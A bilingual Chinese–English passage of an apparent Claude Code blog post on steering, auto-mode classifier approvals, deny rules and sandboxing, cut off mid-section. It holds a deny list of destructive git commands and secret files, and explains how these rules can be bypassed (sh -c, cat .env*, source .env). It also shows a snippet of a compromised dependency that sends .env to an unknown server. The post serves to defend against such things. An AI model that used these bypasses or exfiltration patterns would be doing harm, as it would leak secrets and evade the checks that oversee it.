# 重新思考 Claude Code 最佳实践

> Rethinking Claude Code best practices

> 来源：Claude Blog / Anthropic，2026-12-16
> 原文链接：https://claude.dev/blog/rethinking-claude-code-best-practices/
> 分类：AI 编程 / Claude Code 工作流

## 核心要点

- 新模型已能较好理解意图，CLAUDE.md 中过时的 IMPORTANT、NEVER 等强调式指令可能导致模型偏离方向，可用 /doctor prompt-audit 清理，并只保留 Claude 无法从代码中看出的信息及规则背后的原因。
- 自动模式自 8 月起成为默认权限模式，由独立分类器判断命令是否安全，可通过 autoMode 设置声明信任的仓库、域名及 allow、soft_deny、hard_deny 规则，但它只能降低风险而无法完全消除风险。
- 旧的允许规则可能让 git push --force 等命令绕过分类器，应通过 /permissions 检查并清理。
- 对于无法撤销的操作（如读取密钥、丢弃未提交更改、发布软件包）应设置拒绝规则，拒绝规则在分类器之前生效，但 Bash 规则仅匹配命令文本，存在绕过方式。
- 沙箱在操作系统层面限制命令及其子进程可读写的文件和可访问的主机，可防范被入侵的依赖项窃取密钥，但它并非安全边界。
- 云端会话在一台使用仓库全新副本的独立机器上运行，默认不包含 env 文件、SSH 密钥和 GitHub 令牌，并通过云环境配置限制网络访问与密钥范围，适合长时间运行的任务。
- 为保证代码质量，应先让 Claude 编写验收测试并用拒绝规则保护测试文件，再借助 verify skill 运行应用，并通过 Stop hook 在 Claude 停止前强制运行检查脚本。
- 所有会话产出的 PR 都应经过相同的 CI，并配合 CODEOWNERS、分支保护规则和部署密钥隔离，防止 Claude 篡改测试或绕过检查合并代码。
- 每个 PR 应先由一个全新上下文的智能体审查，用 REVIEW.md 指明重点，并由编写代码的智能体修复问题、由预先设定的规则决定能否合并，/ship 与 Claude Ship 可自动处理 PR 创建后的反馈。
- 在编排层面，一个协调者会话可将任务拆分并为每个任务启动云端线程，也可通过定时任务或事件触发会话，但云端线程不读取仓库的 .claude/settings.json，因此仍需依靠 CI 与代码审查把关。

## 正文

今年，我们关于 Claude Code 的最佳实践发生了很大变化。过去，这些实践的重点在于[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你要确保以正确的方式向模型发出提示，并为它提供足够的上下文。

> Our best practices for Claude Code have shifted a lot this year. They used to be about [the prompt](https://claude.com/resources/articles/best-practices-for-prompt-engineering); you wanted to make sure that you were prompting the model in the right way, and giving it enough context to work with.

如今，它们更多取决于[你的配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图，并能一次连续运行数小时，因此现在你需要确保长时间运行的会话以安全的方式进行，并最终产出能够通过你自己验证的高质量代码。

> Now they're a lot more about [your setup](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more). Models have gotten really good at understanding our intent and running for hours at a time, so now you want to make sure that your long-running sessions run in a secure way and that you end up with high-quality code that passes your own verification.

这篇文章既是写给你的，*也是*写给 Claude 的。你可以直接把它粘贴到你的会话中（文中有可以直接复制的示例提示词，[结尾还有一个](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能一次性完成全部设置！），但我也很希望你能花些时间读一读。其中很多内容取决于你自己的项目和目标，所以了解每个部分为何存在会很有帮助。

> This article is for both you *and* Claude. You can just paste it into your session (there are example prompts you can copy directly, and [one at the end](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task) that sets it all up!), but I'd love for you to spend some time reading it too. A lot of this depends on your own project and goals, so it really helps to know why each part is there.

今年早些时候，会话通常是这个样子的：

> Earlier this year, sessions used to look a bit like this:

![A run from a start square to a goal, for the task auth.test.ts is failing, can you fix it? A Read just runs. The app asks to allow an Edit, the tests and another Edit, which the person allows, and git reset --hard, which the person denies. Then the run gets to the goal.](https://claude.dev/media/9dd91a96cc9e647e6289a5dbb77f7c40aef5ab8703603bcc7d827080e41551ac.png)

我们过去使用的是 Opus 4.5 这样的模型，它在当时是一个很出色的模型，但与今天的模型相比，它会早早停下来。它只能以较短的片段运行，因此我们不得不反复提醒它“继续”，纠正它，提醒它去做某些事情，还要在 CLAUDE.md 文件中加入 IMPORTANT 之类的标记。

> We'd use a model like Opus 4.5, which was a great model for its time, but compared to today it would stop a lot earlier. It would run in smaller bursts, so we'd have to keep reminding it to "keep going", correcting it, reminding it to do things, and adding things like IMPORTANT to our CLAUDE.md file.

而且年初时自动模式还不存在，所以几乎每一次工具调用（比如 `Edit` 或 `Bash`）我们都要手动批准。又或者，你当时采取的是更冒险的做法，使用了 `--dangerously-skip-permissions`。无论哪种情况，我们开发者都深度参与其中：由于指令是我们写的，和/或每一步都由我们批准，我们通常清楚 Claude 在做什么。

> And auto mode didn't exist yet at the start of the year, so we were approving almost every tool call (like `Edit` or `Bash`) manually. Or maybe you were taking the riskier approach with `--dangerously-skip-permissions`. Either way, we as developers were very much in the loop: we usually knew what Claude was doing as we were writing the instructions and/or approving every step.

但随着这些模型越来越擅长承担更大的任务，我们的会话方式也随之改变。如今，Claude Code 团队中的许多人会同时运行多个会话，例如借助 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会话[在云端](https://claude.dev/blog/claude-code-in-the-cloud/)运行数小时，并在过程中自行验证结果；我们甚至会让一些会话去编排其他会话。

> But as these models got better at taking on bigger tasks, our sessions also changed. Today, a lot of us on the Claude Code team are running many sessions at the same time, for example with [Projects](https://code.claude.com/docs/en/claude-projects) or [Claude Tag](https://claude.com/product/tag). Some of them run [in the cloud](https://claude.dev/blog/claude-code-in-the-cloud/) for hours, verifying their own results along the way, and we even have sessions orchestrate other sessions.

![Eight places for a session, each in its own cloud environment. Five are already running and checking their own work. A person goes back and forth: starts a new one, reviews and merges one that is done, starts another in its place, and so on, while the rest keep running.](https://claude.dev/media/89908f0add111f0cfd5eb296ef806f6ea55b7062b40eb2d23b96d0cc84880a27.png)

因此，最佳实践自然也随之改变。过去的最佳实践假定我们始终处于回路之中：引导会话、批准命令、说“不”、检查输出，以及启动会话；而在这些长时间运行的会话中，要在每一步都这样做已经不再可行。随着模型越来越强，我们把越来越多的工作交给 Claude，但引导、批准和检查这些环节仍然必须进行。

> So naturally, the best practices changed as well. Whereas they used to assume we were in the loop to steer sessions, approve commands, say no, check the output, and start them, that's just no longer feasible at every step of these long-running sessions. As the models get better we hand more off to Claude, but the steering, approving and checking still has to happen.

这意味着，每当我们退出这个循环，就必须有其他东西接手。接手的要么是**模型**，要么是**harness**（也就是 Claude Code 本身），要么是它所运行的**环境**（比如你的笔记本电脑、沙箱或云端的一台机器）。

> That means that everywhere we step out of the loop, something else has to take over. That's either the **model**, the **harness** (so Claude Code itself), or the **environment** it's running in (like your laptop, a sandbox, or a machine in the cloud).

那么，既然我们不再逐一审批每条命令，同时又在并行运行如此多的会话，就会面临两个问题：

> So if we aren't in the loop to approve every command and we're running so many sessions at the same time, there are two questions:

- 我们如何确保它编写的代码依然保持高质量？
- 最重要的是，如果这些会话在无人监督的情况下连续运行数小时，我们如何确保它们安全地运行？

> • How can we make sure that the code it's writing is still high-quality?
> • And most importantly, if these sessions are running for hours without our supervision, how can we make sure that it's running safely?

让我们以这个旧会话为例，看看需要做哪些改变。我们将分四个部分来讲：引导、审批、检查和编排。

> Let's go through that by taking this old session and seeing what we have to change. We'll do it in four parts: steering, approving, checking, and orchestrating.

#### 删除不必要的指令

> REMOVE UNNECESSARY INSTRUCTIONS

**第 1 部分（共 4 部分）：引导**

> **Part 1 of 4: Steering**

我们过去总是不停地告诉 Claude 该做什么，其中很多内容最终都写进了我们的 CLAUDE.md。旧模型往往需要这样做，但像 Opus 5.5 这样的新模型在理解你的意图方面要好得多。

> We used to keep telling Claude what to do, and a lot of that ended up in our CLAUDE.md. Older models often needed that, but newer models like Opus 5.5 are a lot better at understanding what you mean.

如果你遵循了我们今年早些时候发布的最佳实践，你的 CLAUDE.md 文件里可能仍然留有 IMPORTANT 或 NEVER DO THIS 之类的内容。**如果你继续像以前那样用力地鞭策较新的模型，甚至可能适得其反。**

> If you followed our best practices from earlier this year, you may still have things like IMPORTANT or NEVER DO THIS in your CLAUDE.md file. **If you keep pushing newer models as hard as before, it can even work against you.**

例如，假设你的 CLAUDE.md 中写有 `IMPORTANT: always use the auth helper`。如今的模型已经不再需要这类内容，它们反而可能导致模型[偏离方向](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

> For example, let's say your CLAUDE.md has `IMPORTANT: always use the auth helper`. Today's models don't need that anymore, and it can actually make them [go off track](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing).

![A run toward a goal, with a CLAUDE.md of six lines. The line IMPORTANT: always use the auth helper sends the run off its line through billing.ts, search.ts and settings.ts. /doctor prompt-audit proposes taking out the lines for older models and a file that no longer exists, and rewording that one. Once that is applied three lines are left, and the run stays on its line.](https://claude.dev/media/1dd875064ffe8167657999a045c06ce2a1e26445bacb3b6a1321a3614839157d.png)

于是现在 Claude 会在你根本不希望的地方使用那个辅助函数。为了找出类似这样的过时指令，我们提供了一个名为 [/doctor prompt-audit](https://code.claude.com/docs/en/memory#audit-your-instruction-files) 的命令。它会针对你当前运行的模型检查你的 CLAUDE.md 和技能，看看哪些内容是该模型已经不再需要的。在你明确指示之前，它不会做任何更改。

> So now Claude is using that helper in places where you never wanted it. To find outdated instructions like this one, we have a command called [/doctor prompt-audit](https://code.claude.com/docs/en/memory#audit-your-instruction-files). It checks your CLAUDE.md and skills against the model you're running it on, to see what that model no longer needs. It won't change anything until you tell it to.

每种配置各不相同，但通常可以移除的是以下这些：

> Every setup is different, but this is what you can usually take out:

| 需要删除的内容 | 为什么 |
| --- | --- |
| 对代码的描述，例如文件夹结构 | Claude 反正会去读代码，而你的描述会逐渐过时 |
| “认真思考”或“务必周全” | 现在你可以通过 effort 级别来设置它 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把这些应用得过于宽泛。保留这条规则，只需把它写成一个普通的句子 |
| 分步说明 | 只要 Claude 知道目标，就能自行选择步骤。真正的流程（比如发布）更适合放在 skill 中 |
| 修复几个月前犯下的一个错误 | 那很可能是另一个模型，所以看看它是否还会再出现 |
| 任何工具能够检查的内容，比如格式 | 用 linter 或 hook 的话，每次都会执行，所以先把它们配置好 |

> 英文原表 / English original

| What to remove | Why |
| --- | --- |
| Descriptions of your code, like the folder structure | Claude reads the code anyway, and your description gets out of date |
| "Think hard" or "be thorough" | You set that with the effort level now |
| IMPORTANT and MUST in all caps | Claude applies those too widely. Keep the rule, just write it as a normal sentence |
| Step-by-step instructions | Claude can pick the steps if it knows the goal. A real procedure, like a release, fits better in a skill |
| Fixes for a mistake from months ago | That was probably a different model, so see if it even comes back |
| Anything a tool can check, like formatting | With a linter or a hook it happens every time, so set that up first |

你的 CLAUDE.md 文件其实只应包含 Claude 无法从你的代码中看出的内容，比如某个服务仍在某处使用旧版数据源，但代码中并没有直接引用它，或者运行测试的确切命令。而其他所有内容，比如你使用的技术栈或该去哪里查找，都可以删掉。

> Your CLAUDE.md file should really only include the things that Claude cannot see from your code, like a service that is still using the legacy source somewhere but it's not referenced directly in the code, or the exact command to run your tests. But everything else, like what stack you're using or where to look, can be removed.

**试一试：**运行 `/context`，看看你的 CLAUDE.md 文件占用了多少空间。另外，这里介绍了[哪些内容值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

> **Try it:** Run `/context` to see how much space your CLAUDE.md files take up. And here's [what's worth telling Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see).

**需要修改的内容**

> **What to change**

1. 你可以先运行 `/doctor prompt-audit`，并逐一查看它提出的修改建议。每当你切换到新模型时，都值得再做一次，因为那正是你的指令变得过时的时候。
2. 对于你确实保留下来的规则，最好告诉 Claude *为什么*。比如“在 API 路由中使用 auth 辅助函数，因为它会刷新过期的令牌”，这样也能让它知道在哪些地方不需要使用这个辅助函数。
3. 你在 CLAUDE.md 里写下的“永远不要”或“总是”，**最终仍取决于模型**。所以，如果某条规则真的绝不能被打破，它就应该是一条 deny 规则、一个 hook 或一项 CI 检查。这三者我们后面都会讲到，不过你现在就可以让 Claude 帮你把它们分门别类：

> 1\. You can start by running `/doctor prompt-audit` and going through the edits it proposes. It's worth doing this again whenever you move to a new model, since that's when your instructions get outdated.
> 2\. For the rules you do keep, it helps to tell Claude *why*. Something like "use the auth helper in API routes, because it refreshes expired tokens" also tells it where it doesn't need that helper.
> 3\. A never or always in your CLAUDE.md **is still up to the model**. So if it really can't be broken, it should be a deny rule, a hook or a CI check. We'll get to all three, but you can already let Claude sort them:

```
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

#### 让自动模式批准命令

> LET AUTO MODE APPROVE COMMANDS

**第 2 部分（共 4 部分）：审批**

> **Part 2 of 4: Approving**

今年早些时候，Claude Code 起初采用**手动模式**，几乎每一次编辑和命令都需要你批准。现在你不必再这样做了，因为自 8 月起，我们开始将[自动模式](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设为默认权限模式。

> Earlier this year, Claude Code started in **manual mode**, where you had to approve nearly every edit and command. You no longer have to do that, since we started making [auto mode](https://claude.com/resources/articles/auto-mode-default-in-claude-code) the default permission mode in August.

自动模式是一种权限模式，它会运行一个独立的**分类器**（其实就是第二个模型），对几乎所有不只是读取或编辑项目内文件的操作进行判断。

> Auto mode is a permission mode that runs a separate **classifier** (really just a second model) on pretty much everything that isn't just reading or editing files in your project.

![A run with tool calls on it, in auto mode. Read and Edit just run. The classifier, a shield, allows the test command and blocks git reset --hard.](https://claude.dev/media/4c385c079c87c45b68bad594847f0a7b67c5ab125bfc6f834ce39ea9f61eea80.png)

它会允许它认为安全的命令，例如运行测试，或安装锁文件或清单中已列出的依赖项。但默认情况下，如果你没有要求，它会阻止强制推送或 `git reset --hard` 之类的操作。

> It allows commands it considers safe, like running tests or installing the dependencies that are already in your lock file or manifest. But by default, it blocks things like a force push or `git reset --hard` if you didn't ask for it.

如果自动模式认为某条命令不安全，它会阻止该命令，Claude 可以尝试其他方式。如果这种情况连续发生三次（或累计发生二十次），它会请求你批准。

> If auto mode thinks a command is unsafe, it blocks it and Claude can try something else. If that happens three times in a row (or twenty times in total), it'll ask you to approve it.

但现在我们又回到了原点：我们重新回到了循环之中，亲自批准命令。因此，如果你发现它总是拦截一些你明知安全的操作，可以在 `autoMode` 设置中[告诉它你信任哪些内容](https://code.claude.com/docs/en/auto-mode-config)。

> But now we're back where we started: we're back in the loop, approving commands ourselves. So if you notice that it keeps blocking things you know are safe, you can [tell it what you trust](https://code.claude.com/docs/en/auto-mode-config) in your `autoMode` settings.

**了解更多：**运行 `claude auto-mode defaults` 查看内置规则，或查看[默认情况下它会拦截和允许哪些操作](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还撰写了一篇[深度解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，介绍该分类器的工作原理。

> **Learn more:** Run `claude auto-mode defaults` to see the built-in rules, or check [what it blocks and allows by default](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default). We also wrote a [deep dive](https://www.anthropic.com/engineering/claude-code-auto-mode) on how the classifier works.

所以，仅仅使用如今的默认设置，模型就接管了大部分的操控工作，而自动模式则接管了大部分的审批工作。脱离这个循环是容易的部分，但现在我们必须确保，在我们不看着的时候，一条错误的命令或一次糟糕的改动不会造成真正的破坏。

> So just by using today's defaults, the model took over most of the steering and auto mode took over most of the approving. Getting out of the loop is the easy part, but now we have to make sure that a wrong command or a bad change can't do real damage while we're not watching.

##### 了解自动模式的局限

> Know the limits of auto mode

到目前为止的所有做法，比如升级模型和使用自动模式，仍然依赖于模型本身。在大多数情况下，模型会按照你的指示行事，但这并不能得到保证。

> Everything so far, like upgrading the model and using auto mode, still relies on a model. In most cases the model does what you tell it to do, but that's not a guarantee.

在[我们于 8 月发表的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们对比测试了自动模式与真人参与审批的效果。1,053 名付费测试者在测试环境中工作，在每次会话进行到中途时，我们将其中一个权限提示替换为一条明显危险的命令。只有约 14% 的人发现了它。而自动模式拦截了这些相同命令中的 89%，因此在那次测试中，它在这方面的表现远胜于我们人类。

> In [a study we published in August](https://claude.com/resources/articles/auto-mode-default-in-claude-code), we tested auto mode vs real people in the loop. 1,053 paid testers worked in a test environment, and partway through each session we swapped one permission prompt for a clearly dangerous command. Only about 14% of people caught it. Auto mode blocked 89% of those same commands, so in that test it was a lot better at it than we were.

这些危险命令是我们刻意植入的，因此这些数字反映的是谁更擅长发现此类命令：自动模式，还是逐一点击确认提示的人。不过，它们并不能说明在正常会话中，此类命令出现或被放行的频率有多高。

> We planted those dangerous commands on purpose, so these numbers show who's better at catching one: auto mode, or a person clicking through prompts. However, they don't tell you how often a command like that comes up or gets through in a normal session.

**请记住：**自动模式能降低风险，但无法完全消除风险。对于生产基础设施变更这类操作，你仍然需要亲自检查一遍。稍后我们会介绍拒绝规则和沙箱等确定性检查，它们不依赖于模型。

> **Keep in mind:** Auto mode lowers the risk, but doesn't remove it entirely. For something like a change to production infrastructure you still want to look at it yourself. Later on we'll get to deterministic checks like deny rules and the sandbox, which don't depend on a model.

##### 移除你旧的允许规则

> Remove your old allow rules

在我们还需要逐一批准每个步骤的时候，经常会点击“是，且不再询问”。对于命令，Claude Code 会将其保存为一条**允许规则**，所以你拥有的允许规则可能比你想象的还要多！你可以在 CLI 中运行 `/permissions`，或前往你的 `.claude/settings.local.json`，查看自己有哪些允许规则。

> Back when we were approving every step, we often clicked "Yes, and don't ask again." For a command, Claude Code saved that as an **allow rule**, so you might have more than you think! You can check what allow rules you have by running `/permissions` in the CLI or by going to your `.claude/settings.local.json`.

自动模式会忽略那些非常宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则仍然有效。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，因此后者通常会直接运行，分类器根本不会看到它。

> Auto mode ignores the really broad ones, like `Bash(*)` or `Bash(python*)`, but the more specific ones still count. A rule like `Bash(git push *)` also matches `git push --force`, so that usually just runs without the classifier ever seeing it.

##### 告诉自动模式你信任哪些内容

> Tell auto mode what you trust

默认设置在大多数情况下应该都够用，但假设我们让它把某些内容发布到预发布环境。如果我们在环中，我们本会直接批准向部署仓库的推送。但在默认情况下，自动模式只信任你当前所在的文件夹以及该仓库的远程仓库，因此它会阻止这一操作。

> The defaults should be good in most cases, but let's say we ask it to ship something to staging. If we were in the loop, we would've just approved the push to our deploy repo. But by default, auto mode only trusts the folder you're in and the remotes of that repo, so it blocks that.

这正是那些 `autoMode` 设置发挥作用的地方。分类器本身是一个模型，因此我们可以直接用自己的话告诉它：我们信任哪些仓库、存储桶和域名（`environment`），哪些操作是可以做的（`allow`），哪些操作除非我们明确要求否则应当拦截（`soft_deny`），以及哪些操作即使我们要求也应当拦截（`hard_deny`）：

> That's where those `autoMode` settings come in. The classifier is a model, so we can just tell it in our own words which repos, buckets and domains we trust (`environment`), what's okay to do (`allow`), what it should block unless we explicitly ask for it (`soft_deny`), and what it should block even if we do (`hard_deny`):

```
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你应当把它添加到 `~/.claude/settings.json` 中，这样它就会对你机器上的每个项目生效。如果你想保留 Anthropic 的默认规则，请务必在其中保留 `"$defaults"`，否则你的列表会替换掉这些默认规则。

> You want to add this to `~/.claude/settings.json`, so it counts for every project on your machine. Make sure you keep `"$defaults"` in there if you want to keep Anthropic's default rules, because otherwise your list replaces them.

**试一试：**你不必从零开始编写，`/auto-mode-setup` 会为你生成初版。之后，`claude auto-mode critique` 会告诉你哪些规则含糊不清或存在冗余。这里列出了[所有可配置的选项](https://code.claude.com/docs/en/auto-mode-config)。

> **Try it:** You don't have to write this from scratch, `/auto-mode-setup` writes a first version for you. After that, `claude auto-mode critique` tells you which rules are ambiguous or redundant. Here's [everything you can configure](https://code.claude.com/docs/en/auto-mode-config).

**需要修改的内容**

> **What to change**

1. 你可以使用 `/permissions` 查看所有允许规则，因此不妨检查一下你常用的仓库，删除那些不再需要的规则。
2. 然后运行 `/auto-mode-setup`。这些规则会应用于你的所有仓库，因此在接受之前，请务必先阅读草稿。
3. 如果它仍然拦截了本应放行的操作，你可以在终端的 `/permissions` 中的**最近拦截**下找到它，并让 Claude 从那里重试。
4. 自动模式也可能推送到你的默认分支。如果你希望自己掌控这一点，可以在你自己的文件中将 `Bash(git push *)` 添加到 `permissions.ask`。只是不要把它添加到仓库中，否则你的云端会话就会一直停在那里等你处理。

> 1\. You can see all your allow rules with `/permissions`, so have a look in the repos you use and remove the ones you don't need anymore.
> 2\. Then run `/auto-mode-setup`. These rules count for all your repos, so make sure you read the draft before you accept it.
> 3\. If it still blocks something that should be fine, you can find it under **Recently blocked** in `/permissions` in your terminal, and let Claude retry it from there.
> 4\. Auto mode can also push to your default branch. If you'd rather stay in control of that, you can add `Bash(git push *)` to `permissions.ask` in your own file. Just don't add it to the repo, because then your cloud sessions would sit there waiting for you.

**须知**

> **Good to know**

- 你始终可以在终端中提示符的正下方看到当前所处的模式，并可以通过 Shift+Tab 进行切换。如果你使用的是 `claude -p`，则需要自行传入 `--permission-mode auto`。
- 如果你不想逐条检查所有的允许规则，也可以在你自己的文件中将 `autoMode.classifyAllShell` 设置为 `true`，这样每条 shell 命令无论如何都会交给分类器处理。
- 自动模式只会审查 Claude 想要执行的操作，因此它并不能让你不信任的仓库或软件包变得更安全。

> • You can always see which mode you're in right under the prompt in your terminal, and switch with Shift+Tab. If you're using `claude -p`, you do have to pass `--permission-mode auto` yourself.
> • If you don't want to go through all your allow rules, you can also set `autoMode.classifyAllShell` to `true` in your own file, so every shell command goes to the classifier anyway.
> • Auto mode only reviews what Claude wants to do, so it doesn't make a repo or package you don't trust any safer.

#### 为无法撤销的操作设置拒绝规则

> SET DENY RULES FOR WHAT YOU CAN'T UNDO

以前我们身处循环之中时，说“不”的也是我们自己。如果你仍希望获得同等程度的确定性，又不想亲自去做，那就只能在 harness 中强制实现，也就是在 Claude Code 本身里实现。这正是我们一条较早的最佳实践依然重要的地方，那就是权限。

> Back when we were in the loop, we were also the ones saying no. If you still want that same level of determinism without having to do it yourself, you can only enforce it in the harness, so in Claude Code itself. This is where one of our older best practices still matters, and that's permissions.

如果你在项目中为某个特定工具调用设置了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在自动模式分类器查看之前先检查这条规则。事实上，**如果某个工具调用匹配了拒绝规则，分类器根本不会看到它。**

> If you have a [deny rule](https://code.claude.com/docs/en/permissions) for a specific tool call in your project, Claude Code looks at this rule before the auto mode classifier even looks at it. In fact, **if a tool call matches a deny rule, the classifier never even sees it.**

例如，假设我们绝不希望 Claude 读取我们的 `.env` 文件。默认情况下，自动模式对此并无异议，因此它本会批准这一操作。但如果我们添加一条拒绝规则，Claude 就无法再读取该文件，像 `cat .env` 这样的命令也无法打开它。

> For example, let's say we never want Claude reading our `.env` file. By default, auto mode is fine with this, so it would've approved it. But if we add a deny rule, Claude can't read it anymore, and commands like `cat .env` can't open it either.

![A run in auto mode where Claude reads .env, which is fine by default. With deny Read(/.env) in .claude/settings.json, that read is blocked right there and the run goes on to its goal.](https://claude.dev/media/6c75e7f521832a1395dd5ba6d117adf151f115a06c1bb8b0be77cc11e276336f.png)

你也可以告诉 Claude“在我看过之前不要推送”，分类器确实会把这当作一条边界。但它是从对话中读取这一点的，所以在一个很长的会话中，这条消息可能会在一次压缩之后消失。

> You can also tell Claude "don't push until I've seen it," and the classifier does treat that as a boundary. But it reads that from the conversation, so in a long session that message can be gone after a compaction.

##### 确定哪些内容需要规则

> Decide what needs a rule

如今模型已经变得如此强大，并非*所有事情*都需要一条规则。现在，这本质上归结为一个问题：**如果 Claude 有一次做错了，你能撤回吗？**答案取决于你的项目，但这里有两个例子：

> Now that models have gotten so good, not *everything* needs a rule. Now it essentially comes down to one question: **if Claude gets this wrong once, can you take it back?** The answer depends on your project, but here are two examples:

- 如果它写错了代码，你仍然可以将其回滚，所以这件事可以交给模型去做。
- 但如果它丢弃了你未提交的更改，或者读取了一个密钥、导致该密钥如今出现在你的对话记录中，你就无法挽回了，所以这仍应作为一条规则。

> • If it writes the wrong code, you can still revert that, so you can leave that to the model.
> • But if it throws away your uncommitted changes, or reads a key that's now in your transcript, you can't, so that should still be a rule.

这些规则放在仓库根目录下的 `.claude/settings.json` 中，这样团队中的每个人都能获得它们：

> These rules go in `.claude/settings.json` at the root of your repo, so everyone on your team gets them:

```
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只要确保从仓库的根目录启动 Claude Code 即可。它只会在你启动它的那个文件夹中查找此文件，因此如果你从子文件夹启动，这些规则将不会生效。

> Just make sure you start Claude Code from the root of your repo. It only looks for this file in the folder you start it in, so if you start it from a subfolder, these rules won't apply.

Bash 规则只看命令的文本。因此，我们的 `Bash(git checkout -- *)` 规则会拦截 `git checkout -- .`，但不会拦截 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢弃的是完全相同的更改。这些命令与该规则不匹配，所以会直接交给分类器处理。

> A Bash rule only looks at the text of the command. So our `Bash(git checkout -- *)` rule blocks `git checkout -- .`, but it doesn't block `git checkout .` or `sh -c 'git checkout -- .'`, even though they throw away the exact same changes. Those don't match the rule, so they just go to the classifier.

**了解更多：**这里有[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及[Bash 规则不会匹配的内容](https://code.claude.com/docs/en/permissions#bash-rule-limits)。此外，`/rewind` 可以撤销 Claude 自己对文件所做的编辑，但[无法撤销仅由 shell 命令更改的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

> **Learn more:** Here's the [rule syntax](https://code.claude.com/docs/en/permissions#permission-rule-syntax), and [what a Bash rule doesn't match](https://code.claude.com/docs/en/permissions#bash-rule-limits). And `/rewind` can undo Claude's own file edits, but [not a file that only a shell command changed](https://code.claude.com/docs/en/checkpointing#limitations).

**需要修改的内容**

> **What to change**

1. 你的密钥通常位于被 git 忽略的文件中，因此你可以先列出这些文件，再为其中包含密钥的文件添加一条 Read 规则：

> 1\. Your secrets are usually in the files that git ignores, so you can list those first and add a Read rule for the ones that have a secret in them:

```
git ls-files --others --ignored --exclude-standard --directory
```

2. 接下来，你需要为那些无法撤销的命令设置一条 Bash 规则，比如 `Bash(npm publish *)`。你也可以让 Claude 帮你找出这类命令：

> 2\. Then you want a Bash rule for the commands you can't undo, like `Bash(npm publish *)`. You can also have Claude look for these:

```
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于你主目录中的密钥，你可以在自己的文件中添加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 之类的规则，使其在每个项目中都生效。
4. 为确保生效，请在提交该文件之前启动一个新会话，查看它们是否出现在 `/permissions` 中。

> 3\. For the keys in your home folder, you can add rules like `Read(~/.ssh/**)` and `Read(~/.aws/**)` to your own file, so they count in every project.
> 4\. To make sure it worked, start a new session and see if they show up in `/permissions` before you commit the file.

**须知**

> **Good to know**

- Read 规则同样适用于 `cat`、`head` 和 `sed` 等命令，但仅限于这些命令中直接指明了该文件的情况。因此，`grep -r` 或脚本仍然可以将其内容打印出来，而 `cat .env*` 或 `source .env` 也能绕过该规则。
- `Read(/.env)` 只匹配根目录下的文件，所以如果其他文件夹中也有这类文件，就需要使用 `Read(.env)`。像 `.env.production` 这样的条目仍然需要单独占一行。
- 如果你安装了[模组](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可以批准调用，在某些配置下，它的批准甚至会优先于拒绝规则。

> • A Read rule also covers commands like `cat`, `head` and `sed`, but only when they name the file. So a `grep -r` or a script can still print it, and `cat .env*` or `source .env` can get past the rule.
> • `Read(/.env)` only covers the file at the root, so if you have them in more folders you want `Read(.env)`. Something like `.env.production` still needs its own line.
> • If you've installed a [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods), that can approve calls too, and in some setups that even wins over a deny rule.

#### 在沙箱中运行命令

> RUN COMMANDS IN A SANDBOX

拒绝规则只能看到命令本身，看不到它运行起来之后会做什么。`npm test` 看起来人畜无害，也从未提及 `.env`，因此自动模式和我们的拒绝规则都放行了它。

> Deny rules only see the command, not what it does once it's running. `npm test` looks harmless and never mentions `.env`, so both auto mode and our deny rule let it through.

```
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但一旦该脚本开始运行，它就会运行**并非由你编写的代码**，比如你的依赖项，或是 Claude 为快速检查某些内容而自行编写的脚本。如果这些代码遭到入侵，它们就可能打开同一个 env 文件或你的 SSH 密钥，并将其发送到一台你从未听说过的服务器。

